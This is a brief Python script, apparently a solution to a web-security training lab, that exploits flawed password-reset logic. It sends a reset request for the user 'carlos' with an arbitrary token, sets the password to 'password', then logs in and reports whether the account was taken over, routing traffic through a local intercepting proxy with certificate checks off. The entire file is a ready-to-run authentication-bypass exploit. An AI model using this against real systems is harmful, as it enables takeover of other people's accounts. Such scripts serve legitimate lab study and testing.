import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def auth_bypass(s,url):
	reset_data={'temp-forgot-password-token':'token','username':'carlos','new-password-1':'password','new-password-2':'password'}
	response=s.post(url+'/forgot-password?temp-forgot-password-token=token',data=reset_data,verify=False,proxies=proxies)
	data={'username':'carlos','password':'password'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		print("[+] Successfully bypassed password reset logic")
	else:
		print("[-] Not successful")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	auth_bypass(s,url)
